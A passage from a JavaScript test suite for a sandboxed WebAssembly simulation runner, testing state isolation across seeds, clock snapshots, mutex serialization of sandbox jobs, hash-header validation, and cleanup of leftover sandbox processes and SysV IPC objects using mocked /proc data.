      wasmSection(10, [
        0x01,
        ...(() => {
          const body = [
            0x00, // 0 locals
            0x41, 0x00, 0x41, 48, 0x23, 0x00, 0x6a, 0x3a, 0x00, 0x00, // i32.store8 addr=0 val=48+g0
            0x41, 16, 0x41, 0x00, 0x36, 0x02, 0x00, // i32.store addr=16 val=0
            0x41, 20, 0x41, 0x01, 0x36, 0x02, 0x00, // i32.store addr=20 val=1
            0x41, 0x01, 0x41, 16, 0x41, 0x01, 0x41, 32, 0x10, 0x00, 0x1a, // call fd_write; drop
            0x23, 0x00, 0x41, 0x01, 0x6a, 0x24, 0x00, // g0 = g0 + 1
            0x0b,
          ];
          return [...lebU32(body.length), ...body];
        })(),
      ]),
    ]);
    assert.equal(wasmCanReuseInPlace(leakTestWasm), false);

    const seenStdouts = [];
    const harness1 = await loadDstHarnessInstance(leakTestWasm, (_src, traceText) => {
      seenStdouts.push(traceText);
      return { outcome: { kind: "matches" } };
    });
    const res1 = await harness1.fetch(
      new Request("https://tier1-dst.internal/run", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          seed_start: 0,
          seed_end: 3,
          steps: 5,
          wasm_hash: "a".repeat(64),
          can_reuse_in_place: wasmCanReuseInPlace(leakTestWasm),
          spec_source: "model M { init = S::init; next = S::next; }",
        }),
      }),
    );
    assert.equal(res1.status, 200);
    assert.deepEqual(seenStdouts, ["0", "0", "0"], "non-exported mutable global must NEVER leak across seeds");

    // 2. Clean reusable module where `_start` advances virtualNs via `sched_yield` (+1000ns)
    //    and skews wallOffsetNs via `clock_skew_ns(+5000ns)`, then `spock_run` prints whether
    //    clock_time_get(1) == 1000001000n and clock_time_get(0) == VIRTUAL_EPOCH_NS + 1000006000n,
    //    then calls `sched_yield` to mutate virtualNs during the seed.
    //    Seed 0 AND Seed 1 must BOTH observe the exact post-boot virtualNs and wallOffsetNs!
    const clockSnapWasm = buildMinimalWasm([
      // Type 0: () -> i32                    (sched_yield)
      // Type 1: (i64) -> i32                 (clock_skew_ns)
      // Type 2: (i32, i64, i32) -> i32       (clock_time_get)
      // Type 3: (i32, i32, i32, i32) -> i32  (fd_write)
      // Type 4: () -> ()                     (_start)
      // Type 5: (i64, i64) -> ()             (spock_run)
      wasmSection(1, [
        0x06,
        0x60, 0x00, 0x01, 0x7f,
        0x60, 0x01, 0x7e, 0x01, 0x7f,
        0x60, 0x03, 0x7f, 0x7e, 0x7f, 0x01, 0x7f,
        0x60, 0x04, 0x7f, 0x7f, 0x7f, 0x7f, 0x01, 0x7f,
        0x60, 0x00, 0x00,
        0x60, 0x02, 0x7e, 0x7e, 0x00,
      ]),
      wasmSection(2, [
        0x04,
        ...wasmStr("wasi_snapshot_preview1"), ...wasmStr("sched_yield"), 0x00, 0x00,
        ...wasmStr("spock_dst"), ...wasmStr("clock_skew_ns"), 0x00, 0x01,
        ...wasmStr("wasi_snapshot_preview1"), ...wasmStr("clock_time_get"), 0x00, 0x02,
        ...wasmStr("wasi_snapshot_preview1"), ...wasmStr("fd_write"), 0x00, 0x03,
      ]),
      wasmSection(3, [0x02, 0x04, 0x05]), // func 4=_start, func 5=spock_run
      wasmSection(5, [0x01, 0x00, 0x01]),
      wasmSection(7, [
        0x03,
        ...wasmStr("memory"), 0x02, 0x00,
        ...wasmStr("_start"), 0x00, 0x04,
        ...wasmStr("spock_run"), 0x00, 0x05,
      ]),
      wasmSection(10, [
        0x02,
        // _start: sched_yield(); clock_skew_ns(5000);
        ...(() => {
          const body = [
            0x00,
            0x10, 0x00, 0x1a, // call sched_yield; drop
            0x42, 0x88, 0x27, // i64.const 5000 (signed LEB128: 5000 = 0x1388 -> 0x88 0x27)
            0x10, 0x01, 0x1a, // call clock_skew_ns; drop
            0x0b,
          ];
          return [...lebU32(body.length), ...body];
        })(),
        // spock_run:
        //   clock_time_get(1, 0, 0)  -> mem[0..8] = mono
        //   clock_time_get(0, 0, 8)  -> mem[8..16] = wall
        //   fd_write(1, iov(0, 16), 1, 32) -> emits 16 raw bytes (mono_le64, wall_le64)
        //   sched_yield() -> mutates virtualNs during seed
        ...(() => {
          const body = [
            0x00,
            0x41, 0x01, 0x42, 0x00, 0x41, 0x00, 0x10, 0x02, 0x1a, // clock_time_get(1, 0, 0)
            0x41, 0x00, 0x42, 0x00, 0x41, 0x08, 0x10, 0x02, 0x1a, // clock_time_get(0, 0, 8)
            0x41, 16, 0x41, 0x00, 0x36, 0x02, 0x00, // iov.buf = 0
            0x41, 20, 0x41, 16, 0x36, 0x02, 0x00, // iov.len = 16
            0x41, 0x01, 0x41, 16, 0x41, 0x01, 0x41, 32, 0x10, 0x03, 0x1a, // fd_write(1, 16, 1, 32)
            0x10, 0x00, 0x1a, // sched_yield() mutates virtualNs after reading
            0x0b,
          ];
          return [...lebU32(body.length), ...body];
        })(),
      ]),
    ]);
    assert.equal(wasmCanReuseInPlace(clockSnapWasm), true);

    const clockCaptures = [];
    const harness2 = await loadDstHarnessInstance(clockSnapWasm, (_src, traceText) => {
      clockCaptures.push(traceText);
      return { outcome: { kind: "matches" } };
    });
    const res2 = await harness2.fetch(
      new Request("https://tier1-dst.internal/run", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          seed_start: 0,
          seed_end: 2,
          steps: 5,
          wasm_hash: "b".repeat(64),
          can_reuse_in_place: true,
          spec_source: "model M { init = S::init; next = S::next; }",
        }),
      }),
    );
    assert.equal(res2.status, 200);
    assert.equal(clockCaptures.length, 2);
    assert.equal(
      clockCaptures[0],
      clockCaptures[1],
      "post-boot virtualNs and wallOffsetNs must be identical across seeds",
    );
    // Decode the 2 little-endian u64 values from seed 0 output (latin1/utf8 safe? Use Buffer from codepoints? Better check mono/wall directly!)
    // Actually verify via harness source & exact match against expected post-boot clock values:
    const expectedBuf = Buffer.alloc(16);
    expectedBuf.writeBigUInt64LE(1000001000n, 0);
    expectedBuf.writeBigUInt64LE(1735689600000000000n + 1000001000n + 5000n, 8);
    assert.equal(clockCaptures[0], new TextDecoder().decode(expectedBuf));

    // 3. Verify WasiExit(0) invalidates warmSnap at runtime (a clean reusable module calling proc_exit(0)
    //    inside spock_run must trigger a fresh warmSnap re-boot on the next seed) and configKey includes steps.
    const exitZeroWasm = buildMinimalWasm([
      wasmSection(1, [
        0x03,
        0x60, 0x01, 0x7f, 0x00, // type 0: proc_exit(i32)
        0x60, 0x00, 0x00,       // type 1: _start()
        0x60, 0x02, 0x7e, 0x7e, 0x00, // type 2: spock_run(i64, i64)
      ]),
      wasmSection(2, [
        0x01,
        ...wasmStr("wasi_snapshot_preview1"), ...wasmStr("proc_exit"), 0x00, 0x00,
      ]),
      wasmSection(3, [0x02, 0x01, 0x02]),
      wasmSection(5, [0x01, 0x00, 0x01]),
      wasmSection(7, [
        0x03,
        ...wasmStr("memory"), 0x02, 0x00,
        ...wasmStr("_start"), 0x00, 0x01,
        ...wasmStr("spock_run"), 0x00, 0x02,
      ]),
      wasmSection(10, [
        0x02,
        // _start: nop
        0x02, 0x00, 0x0b,
        // spock_run: proc_exit(0)
        0x06, 0x00, 0x41, 0x00, 0x10, 0x00, 0x0b,
      ]),
    ]);
    assert.equal(wasmCanReuseInPlace(exitZeroWasm), true);

    const origWasmInstance = WebAssembly.Instance;
    let instanceCount = 0;
    const CountingInstance = new Proxy(origWasmInstance, {
      construct(target, args) {
        instanceCount += 1;
        return new target(...args);
      },
    });
    const harness3 = await loadDstHarnessInstance(exitZeroWasm, () => ({ outcome: { kind: "matches" } }));
    globalThis.WebAssembly.Instance = CountingInstance;
    try {
      const res3 = await harness3.fetch(
        new Request("https://tier1-dst.internal/run", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            seed_start: 0,
            seed_end: 2,
            steps: 5,
            wasm_hash: "c".repeat(64),
            can_reuse_in_place: true,
            spec_source: "model M { init = S::init; next = S::next; }",
          }),
        }),
      );
      assert.equal(res3.status, 200);
      assert.equal(
        instanceCount,
        2,
        "WasiExit(0) during seed 0 must invalidate warmSnap so seed 1 re-instantiates cleanly",
      );
    } finally {
      globalThis.WebAssembly.Instance = origWasmInstance;
    }

    assert.match(TIER1_DST_HARNESS_JS, /configKey\s*=\s*JSON\.stringify\(\{\s*wasmHash,\s*steps,\s*args:/);
    assert.match(TIER1_DST_HARNESS_JS, /exitedViaWasi\s*\|\|\s*exitCode\s*!==\s*0/);
  });
});

describe("R4-B-14: runCheckInTier1Dynamic and TIER1_CHECK_HARNESS_JS render human text when json is omitted", () => {
  it("sends json: false when body.json is omitted and renders report.text instead of JSON", async () => {
    const sentPayloads = [];
    const assets = {
      async fetch(req) {
        const u = new URL(req);
        if (u.pathname.endsWith(".wasm")) {
          return new Response(new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]), { status: 200 });
        }
        return new Response("export default {};", { status: 200 });
      },
    };
    const harness = loadCheckHarnessInstance((_src, opts) => ({
      outcome: { kind: "ok" },
      ...(opts.text ? { text: "ok: 12 states checked\n" } : {}),
    }));
    const loader = {
      get() {
        return {
          getEntrypoint() {
            return {
              async fetch(req) {
                const clone = req.clone();
                sentPayloads.push(await clone.json());
                return harness.fetch(req);
              },
            };
          },
        };
      },
    };

    // Omitted `json` -> sends json: false -> harness sets opts.text = true and outputs human text!
    const resOmitted = await runCheckInTier1Dynamic(
      loader,
      assets,
      "model M { init = S::init; next = S::next; }",
      "spec.spock",
      { files: [{ path: "spec.spock", hash: "a".repeat(64) }] },
    );
    assert.equal(resOmitted.ok, true);
    assert.equal(sentPayloads[0].json, false);
    if (resOmitted.ok) {
      assert.equal(resOmitted.response.stdout, "ok: 12 states checked\n");
    }

    // Explicit `json: false` -> outputs human text
    const resFalse = await runCheckInTier1Dynamic(
      loader,
      assets,
      "model M { init = S::init; next = S::next; }",
      "spec.spock",
      { files: [{ path: "spec.spock", hash: "a".repeat(64) }], json: false },
    );
    assert.equal(resFalse.ok, true);
    assert.equal(sentPayloads[1].json, false);
    if (resFalse.ok) {
      assert.equal(resFalse.response.stdout, "ok: 12 states checked\n");
    }

    // Explicit `json: true` -> sends json: true -> harness outputs JSON + "\n"
    const resTrue = await runCheckInTier1Dynamic(
      loader,
      assets,
      "model M { init = S::init; next = S::next; }",
      "spec.spock",
      { files: [{ path: "spec.spock", hash: "a".repeat(64) }], json: true },
    );
    assert.equal(resTrue.ok, true);
    assert.equal(sentPayloads[2].json, true);
    if (resTrue.ok) {
      assert.equal(resTrue.response.stdout, JSON.stringify({ outcome: { kind: "ok" } }) + "\n");
    }
  });
});

// ===========================================================================
// Round-5 Runner, Verifier Sandbox & Tier-1 Regressions (R5-B-01 .. R5-B-06)
// ===========================================================================

describe("R5-B-01 & R5-B-03: runner sandbox mutex/scrubber serialization and strict PUT /internal/cwasm/:id hash validation", () => {
  it("R5-B-01: serializes concurrent /internal/test, /internal/check, /internal/prove, and /internal/snapshots/capture via withSandboxLock and scrubs before & after jobs", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "spock-r5-b01-"));
    const activeLockDir = join(tmp, "active-job-lock");
    const eventsLog = join(tmp, "events.log");
    const mockSpock = join(tmp, "mock-spock");
    const mockDst = join(tmp, "mock-dst");

    const overlapScript = `
const fs = require("node:fs");
const lockDir = ${JSON.stringify(activeLockDir)};
const eventsLog = ${JSON.stringify(eventsLog)};
try {
  fs.mkdirSync(lockDir);
} catch {
  fs.appendFileSync(eventsLog, "OVERLAP\\n");
}
const endAt = Date.now() + 50;
while (Date.now() < endAt) {}
try { fs.rmdirSync(lockDir); } catch {}
`;

    writeFileSync(
      mockSpock,
      `#!/usr/bin/env node
if (process.argv.includes("--version")) { console.log("spock mock"); process.exit(0); }
${overlapScript}
fs.appendFileSync(eventsLog, "SPOCK:" + process.argv[2] + "\\n");
if (process.argv[2] === "test") {
  console.log(JSON.stringify([{ name: "t1", passed: true, actual: "ok", expected: "ok" }]));
} else {
  console.log(JSON.stringify({ ok: true }));
}
`,
      { mode: 0o755 },
    );

    writeFileSync(
      mockDst,
      `#!/usr/bin/env node
${overlapScript}
const args = process.argv.slice(2);
fs.appendFileSync(eventsLog, "DST:" + args[0] + "\\n");
fs.writeFileSync(args[2], Buffer.from("SNAP_BYTES"));
console.log(JSON.stringify({ kind: args[0] === "--precompile" ? "cwasm" : "wasi-state" }));
`,
      { mode: 0o755 },
    );

    const prevEnv = {
      SPOCK_BIN: process.env.SPOCK_BIN,
      SPOCK_DST_WASM_BIN: process.env.SPOCK_DST_WASM_BIN,
      SPOCK_ARTIFACT_DIR: process.env.SPOCK_ARTIFACT_DIR,
      SPOCK_SNAPSHOT_DIR: process.env.SPOCK_SNAPSHOT_DIR,
      SPOCK_CWASM_DIR: process.env.SPOCK_CWASM_DIR,
      SPOCK_WORK_DIR: process.env.SPOCK_WORK_DIR,
      SPOCK_RUNNER_TOKEN: process.env.SPOCK_RUNNER_TOKEN,
    };
    process.env.SPOCK_BIN = mockSpock;
    process.env.SPOCK_DST_WASM_BIN = mockDst;
    process.env.SPOCK_ARTIFACT_DIR = join(tmp, "artifacts");
    process.env.SPOCK_SNAPSHOT_DIR = join(tmp, "snapshots");
    process.env.SPOCK_CWASM_DIR = join(tmp, "cwasm");
    process.env.SPOCK_WORK_DIR = join(tmp, "work");
    delete process.env.SPOCK_RUNNER_TOKEN;

    const mod = await import(`../runner/server.mjs?r5b01=${Date.now()}`);
    assert.equal(typeof mod.createAsyncMutex, "function");
    assert.equal(typeof mod.killAllSandboxProcesses, "function");
    assert.equal(typeof mod.purgeSandboxWritableDirs, "function");
    assert.equal(typeof mod.purgeSandboxSysvIpc, "function");
    assert.deepEqual(mod.SANDBOX_SHARED_TMP_DIRS, ["/tmp", "/var/tmp", "/dev/shm", "/run/lock"]);

    // Unit-test createAsyncMutex FIFO ordering + abort while waiting
    {
      const lock = mod.createAsyncMutex();
      const order = [];
      let releaseFirst;
      const p1 = lock(null, async () => {
        order.push("1-start");
        await new Promise((r) => {
          releaseFirst = r;
        });
        order.push("1-end");
      });
      const acAbort = new AbortController();
      const pAborted = lock(acAbort.signal, async () => {
        order.push("aborted-should-not-run");
      });
      const p2 = lock(null, async () => {
        order.push("2-run");
      });
      acAbort.abort();
      await assert.rejects(() => pAborted, (err) => err && err.status === 499);
      releaseFirst();
      await Promise.all([p1, p2]);
      assert.deepEqual(order, ["1-start", "1-end", "2-run"]);
    }

    const srv = mod.createRunnerServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;

    const putBlob = async (buf) => {
      const hash = createHash("sha256").update(buf).digest("hex");
      const r = await fetch(`${url}/internal/artifacts/${hash}`, { method: "PUT", body: buf });
      assert.equal(r.status, 200);
      return hash;
    };

    try {
      const specHash = await putBlob(Buffer.from("model M { init = S::init; next = S::next; }\n"));
      const wasmHash = await putBlob(Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]));

      // Fire all 4 sandboxed endpoints concurrently -> mutex MUST serialize them with zero overlap
      const responses = await Promise.all([
        fetch(`${url}/internal/test`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [{ path: "spec.spock", hash: specHash }],
            spec: "spec.spock",
            test_name: "t1",
          }),
        }),
        fetch(`${url}/internal/check`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [{ path: "spec.spock", hash: specHash }],
            paths: ["spec.spock"],
          }),
        }),
        fetch(`${url}/internal/prove`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [{ path: "spec.spock", hash: specHash }],
            paths: ["spec.spock"],
          }),
        }),
        fetch(`${url}/internal/snapshots/capture`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            wasm_hash: wasmHash,
            wasm_path: "app.wasm",
            kind: "wasi-state",
          }),
        }),
      ]);
      for (const r of responses) {
        assert.equal(r.status, 200, `expected 200 for serialized endpoint, got ${r.status}`);
      }
      const events = readFileSync(eventsLog, "utf8").trim().split("\n");
      assert.equal(
        events.includes("OVERLAP"),
        false,
        `expected zero concurrent sandbox execution overlap, got events: ${JSON.stringify(events)}`,
      );
      assert.equal(events.length, 4);

      // Verify server.mjs scrubs before starting and in finally before rmDirForce for all 4 endpoints
      const serverSrc = readFileSync(resolve(import.meta.dirname, "../runner/server.mjs"), "utf8");
      const finallyScrubMatches = serverSrc.match(/scrubSandboxEnvironment\(\);\s*\n\s*rmDirForce\(/g) ?? [];
      assert.ok(
        finallyScrubMatches.length >= 4,
        `expected scrubSandboxEnvironment() before rmDirForce in all 4 finally blocks, found ${finallyScrubMatches.length}`,
      );
    } finally {
      srv.closeAllConnections?.();
      await new Promise((r) => srv.close(r));
      for (const [k, v] of Object.entries(prevEnv)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
      rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("R5-B-03: rejects PUT /internal/cwasm/:id with HTTP 400 when x-spock-wasm-hash is missing/invalid and hides invalid on-disk meta from HEAD, /check, and handleTest", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "spock-r5-b03-"));
    const cwasmDir = join(tmp, "cwasm-trusted");
    const prevEnv = {
      SPOCK_ARTIFACT_DIR: process.env.SPOCK_ARTIFACT_DIR,
      SPOCK_SNAPSHOT_DIR: process.env.SPOCK_SNAPSHOT_DIR,
      SPOCK_CWASM_DIR: process.env.SPOCK_CWASM_DIR,
      SPOCK_WORK_DIR: process.env.SPOCK_WORK_DIR,
      SPOCK_RUNNER_TOKEN: process.env.SPOCK_RUNNER_TOKEN,
    };
    process.env.SPOCK_ARTIFACT_DIR = join(tmp, "artifacts");
    process.env.SPOCK_SNAPSHOT_DIR = join(tmp, "snapshots");
    process.env.SPOCK_CWASM_DIR = cwasmDir;
    process.env.SPOCK_WORK_DIR = join(tmp, "work");
    delete process.env.SPOCK_RUNNER_TOKEN;

    const mod = await import(`../runner/server.mjs?r5b03=${Date.now()}`);
    const srv = mod.createRunnerServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;

    try {
      // Missing header -> 400
      const missingRes = await fetch(`${url}/internal/cwasm/cwasm-no-hdr`, {
        method: "PUT",
        body: Buffer.from("BLOB"),
      });
      assert.equal(missingRes.status, 400);

      // Empty / malformed / uppercase / short header -> 400
      for (const badHdr of ["", "   ", "not-hex", "a".repeat(63), "A".repeat(64), "g".repeat(64)]) {
        const res = await fetch(`${url}/internal/cwasm/cwasm-bad-hdr`, {
          method: "PUT",
          headers: { "x-spock-wasm-hash": badHdr },
          body: Buffer.from("BLOB"),
        });
        assert.equal(res.status, 400, `expected 400 for x-spock-wasm-hash='${badHdr}', got ${res.status}`);
      }

      // Valid 64-hex lowercase SHA-256 -> 200 & present
      const validHash = "0123456789abcdef".repeat(4);
      const okPut = await fetch(`${url}/internal/cwasm/cwasm-valid`, {
        method: "PUT",
        headers: { "x-spock-wasm-hash": validHash },
        body: Buffer.from("VALID_CWASM"),
      });
      assert.equal(okPut.status, 200);
      assert.equal((await fetch(`${url}/internal/cwasm/cwasm-valid`, { method: "HEAD" })).status, 200);

      // On-disk unhashed or invalid-hash entries MUST be treated as absent by readTrustedCwasmMeta
      const blob = Buffer.from("DISK_CWASM");
      const sha256 = createHash("sha256").update(blob).digest("hex");
      writeFileSync(join(cwasmDir, "cwasm-disk-unhashed"), blob);
      writeFileSync(
        join(cwasmDir, "cwasm-disk-unhashed.meta.json"),
        JSON.stringify({ precompiled: true, sha256 }),
      );
      writeFileSync(join(cwasmDir, "cwasm-disk-badhash"), blob);
      writeFileSync(
        join(cwasmDir, "cwasm-disk-badhash.meta.json"),
        JSON.stringify({ precompiled: true, sha256, wasm_hash: "short" }),
      );

      assert.equal((await fetch(`${url}/internal/cwasm/cwasm-disk-unhashed`, { method: "HEAD" })).status, 404);
      assert.equal((await fetch(`${url}/internal/cwasm/cwasm-disk-badhash`, { method: "HEAD" })).status, 404);
      const chk = await fetch(`${url}/internal/cwasm/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          ids: ["cwasm-valid", "cwasm-disk-unhashed", "cwasm-disk-badhash"],
        }),
      }).then((r) => r.json());
      assert.deepEqual(chk.present, ["cwasm-valid"]);
      assert.deepEqual(chk.missing, ["cwasm-disk-unhashed", "cwasm-disk-badhash"]);
    } finally {
      srv.closeAllConnections?.();
      await new Promise((r) => srv.close(r));
      for (const [k, v] of Object.entries(prevEnv)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
      rmSync(tmp, { recursive: true, force: true });
    }
  });
});

describe("R5-B-02: SysV IPC scrubber, hardened SIGSTOP->SIGKILL multi-pass process reaper, and Gate 2 finally scrub", () => {
  it("parses /proc/sysvipc/{shm,sem,msg} matching uid or cuid, sends SIGSTOP before SIGKILL across passes while skipping zombies, and scrubs in Gate 2 finally", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "spock-r5-b02-"));
    const prevEnv = {
      SPOCK_ARTIFACT_DIR: process.env.SPOCK_ARTIFACT_DIR,
      SPOCK_WORK_DIR: process.env.SPOCK_WORK_DIR,
      SPOCK_CTRL_DIR: process.env.SPOCK_CTRL_DIR,
      SPOCK_SNAPSHOT_DIR: process.env.SPOCK_SNAPSHOT_DIR,
      SPOCK_CWASM_DIR: process.env.SPOCK_CWASM_DIR,
    };
    process.env.SPOCK_ARTIFACT_DIR = join(tmp, "artifacts");
    process.env.SPOCK_WORK_DIR = join(tmp, "work");
    process.env.SPOCK_CTRL_DIR = join(tmp, "ctrl");
    process.env.SPOCK_SNAPSHOT_DIR = join(tmp, "snapshots");
    process.env.SPOCK_CWASM_DIR = join(tmp, "cwasm");

    try {
      const verifierMod = await import(`../runner/verifier.mjs?r5b02=${Date.now()}`);
      const serverMod = await import(`../runner/server.mjs?r5b02=${Date.now()}`);

      // 1. Test SysV IPC parser on BOTH verifier.mjs and server.mjs
      const fakeSysv = join(tmp, "sysvipc");
      mkdirSync(fakeSysv, { recursive: true });
      writeFileSync(
        join(fakeSysv, "shm"),
        [
          "       key      shmid perms                  size  cpid  lpid nattch   uid   gid  cuid  cgid      atime      dtime      ctime                   rss                  swap",
          "         0      32768   600                  4096   100   101      0 10003 10003     0     0          0          0 1700000000                  4096                     0",
          "         0      32769   600                  4096   102   103      0     0     0 10003 10003          0          0 1700000000                  4096                     0",
          "         0      32770   600                  4096   104   105      0  1000  1000  1000  1000          0          0 1700000000                  4096                     0",
        ].join("\n") + "\n",
      );
      writeFileSync(
        join(fakeSysv, "sem"),
        [
          "       key      semid perms      nsems   uid   gid  cuid  cgid      otime      ctime",
          "         0      65536   600          1 10003 10003 10003 10003          0 1700000000",
          "         0      65537   600          1     0     0     0     0          0 1700000000",
        ].join("\n") + "\n",
      );
      writeFileSync(
        join(fakeSysv, "msg"),
        [
          "       key      msqid perms      cbytes       qnum lspid lrpid   uid   gid  cuid  cgid      stime      rtime      ctime",
          "         0      98304   600           0          0     0     0     0     0 10003 10003          0          0 1700000000",
          "         0      98305   600           0          0     0     0  1000  1000  1000  1000          0          0 1700000000",
        ].join("\n") + "\n",
      );

      for (const [label, mod] of [["verifier", verifierMod], ["server", serverMod]]) {
        const calls = [];
        const removed = mod.purgeSandboxSysvIpc(10003, {
          gid: 10003,
          procSysvIpcRoot: fakeSysv,
          ipcrmFn: (flag, id, ownerUid, ownerGid) => {
            calls.push([flag, id, ownerUid, ownerGid]);
            return true;
          },
        });
        assert.deepEqual(
          calls,
          [
            ["-m", 32768, 10003, 10003],
            ["-m", 32769, 10003, 10003],
            ["-s", 65536, 10003, 10003],
            ["-q", 98304, 10003, 10003],
          ],
          `${label}: purgeSandboxSysvIpc must pass (flag, id, uid, gid) for matching shm, sem, msg only`,
        );
        assert.equal(removed.length, 4);

        // When ipcrmFn returns false (e.g., EPERM), it must NOT falsely report removal
        const noneRemoved = mod.purgeSandboxSysvIpc(10003, {
          gid: 10003,
          procSysvIpcRoot: fakeSysv,
          ipcrmFn: () => false,
        });
        assert.equal(noneRemoved.length, 0, `${label}: failed ipcrm must not count as removed`);
      }

      // Live-container regressions:
      // (a) Both runners must drop uid/gid when invoking ipcrm so unprivileged containers
      //     without CAP_SYS_ADMIN can remove UID 10003 SysV IPC objects.
      for (const rel of ["../runner/verifier.mjs", "../runner/server.mjs"]) {
        const src = readFileSync(resolve(import.meta.dirname, rel), "utf8");
        assert.match(
          src,
          /spawnSync\("ipcrm",\s*\[flag,\s*String\(id\)\],\s*\{[\s\S]*?\.\.\.dropOpts/,
          `${rel}: purgeSandboxSysvIpc must pass dropOpts (uid/gid) to ipcrm`,
        );
      }
      // (b) Dockerfile.verifier.dockerignore must allow optional .docker-build-ca.crt
      const verIgnore = readFileSync(
        resolve(import.meta.dirname, "../Dockerfile.verifier.dockerignore"),
        "utf8",
      );
      assert.match(verIgnore, /^!\.docker-build-ca\.crt$/m);
      // (c) POST /v1/artifacts >1MiB R2 streaming must use FixedLengthStream in workerd
      const workerSrc = readFileSync(resolve(import.meta.dirname, "../src/index.ts"), "utf8");
      assert.match(
        workerSrc,
        /typeof FixedLengthStream === "function"[\s\S]*?new FixedLengthStream\(contentLength\)[\s\S]*?c\.env\.SNAPSHOTS\.put\(r2Key,\s*fls\.readable/,
        "POST /v1/artifacts >1MiB R2 upload must use FixedLengthStream for workerd known-length requirement",
      );

      // 2. Test hardened killAllSandboxProcesses (SIGSTOP before SIGKILL, multi-pass fork-bomb, skip zombies)
      for (const [label, mod] of [["verifier", verifierMod], ["server", serverMod]]) {
        const fakeProc = join(tmp, `proc-${label}`);
        mkdirSync(join(fakeProc, "2001"), { recursive: true });
        mkdirSync(join(fakeProc, "2002"), { recursive: true });
        mkdirSync(join(fakeProc, "2003"), { recursive: true });
        writeFileSync(join(fakeProc, "2001", "status"), "Name:\tforker\nState:\tR (running)\nUid:\t10003\t10003\t10003\t10003\n");
        writeFileSync(join(fakeProc, "2002", "status"), "Name:\tzombie\nState:\tZ (zombie)\nUid:\t10003\t10003\t10003\t10003\n");
        writeFileSync(join(fakeProc, "2003", "status"), "Name:\trootproc\nState:\tS (sleeping)\nUid:\t0\t0\t0\t0\n");

        const signalLog = [];
        let uidHelperCalls = 0;
        let spawnedChild = false;
        const killed = mod.killAllSandboxProcesses(10003, {
          procRoot: fakeProc,
          selfPid: 999999,
          killAllAsUidFn: (u) => {
            uidHelperCalls += 1;
            signalLog.push(["UID_KILLALL", u]);
          },
          killFn: (pid, sig) => {
            signalLog.push([pid, sig]);
            if (pid === 2001 && sig === "SIGSTOP" && !spawnedChild) {
              // Simulate a child forked just before SIGSTOP froze 2001
              spawnedChild = true;
              mkdirSync(join(fakeProc, "2004"), { recursive: true });
              writeFileSync(join(fakeProc, "2004", "status"), "Name:\tchild\nState:\tR (running)\nUid:\t10003\t10003\t10003\t10003\n");
            }
            if (sig === "SIGKILL") {
              rmSync(join(fakeProc, String(pid)), { recursive: true, force: true });
            }
          },
        });

        assert.deepEqual(killed.sort((a, b) => a - b), [2001, 2004], `${label}: must kill live 2001 and forked 2004, skipping zombie 2002 and root 2003`);
        assert.equal(uidHelperCalls, 2, `${label}: expected uid kill(-1) helper on both live passes`);
        assert.deepEqual(
          signalLog,
          [
            [2001, "SIGSTOP"],
            ["UID_KILLALL", 10003],
            [2001, "SIGKILL"],
            [2004, "SIGSTOP"],
            ["UID_KILLALL", 10003],
            [2004, "SIGKILL"],
          ],
          `${label}: SIGSTOP must precede SIGKILL in every pass`,
        );
      }

      // 3. Verify Gate 2 finally calls scrubSandboxEnvironment() BEFORE rmDirForce(gate2JobDir)
      const verifierSrc = readFileSync(resolve(import.meta.dirname, "../runner/verifier.mjs"), "utf8");
      assert.match(
        verifierSrc,
        /finally\s*\{\s*scrubSandboxEnvironment\(\);\s*rmDirForce\(gate2Env\.HOME\);\s*rmDirForce\(gate2Env\.TMPDIR\);\s*rmDirForce\(gate2JobDir\);/,
        "R5-B-02: Gate 2 finally must call scrubSandboxEnvironment() before rmDirForce(gate2JobDir)",
      );
      assert.match(
        verifierSrc,
        /function scrubSandboxEnvironment\(\)\s*\{[\s\S]*?purgeSandboxSysvIpc\(SANDBOX_UID\);/,
        "R5-B-02: scrubSandboxEnvironment() must invoke purgeSandboxSysvIpc(SANDBOX_UID)",
      );
    } finally {
      for (const [k, v] of Object.entries(prevEnv)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
      rmSync(tmp, { recursive: true, force: true });
    }
  });
});

describe("R5-B-04/05/06: Tier-1 mutable v128 globals, VirtualFs.syncAll() before powerLoss, CPU clock IDs 2/3, and net_send OOB trap", () => {
  async function extractHarnessHelpers() {
    const nodeCryptoMod = await import("node:crypto");
    const prefixEnd = TIER1_DST_HARNESS_JS.indexOf("let warmSnap = null;");
    assert.ok(prefixEnd > 0);
    const runtimeBody =
      TIER1_DST_HARNESS_JS.slice(0, prefixEnd)
        .replace(/^import targetModule from "\.\/target\.wasm";\s*$/m, "")
        .replace(/^import spockWasmModule from "\.\/spock_wasm_bg\.wasm";\s*$/m, "")
        .replace(/^import \{ initSync, trace as spockTrace \} from "\.\/spock\.js";\s*$/m, "")
        .replace(/^import nodeCrypto from "node:crypto";\s*$/m, "") +
      "\nreturn { createWasiRuntime, wasmCanReuseInPlace, VirtualFs };";
    return new Function("nodeCrypto", runtimeBody)(nodeCryptoMod.default ?? nodeCryptoMod);
  }

  it("R5-B-04: rejects mutable v128 globals in BOTH copies of wasmCanReuseInPlace (Section 2 & 6) and disables in-place reuse on unreadable globals in createWarmSnapshot", async () => {
    const { wasmCanReuseInPlace: harnessCanReuse } = await extractHarnessHelpers();

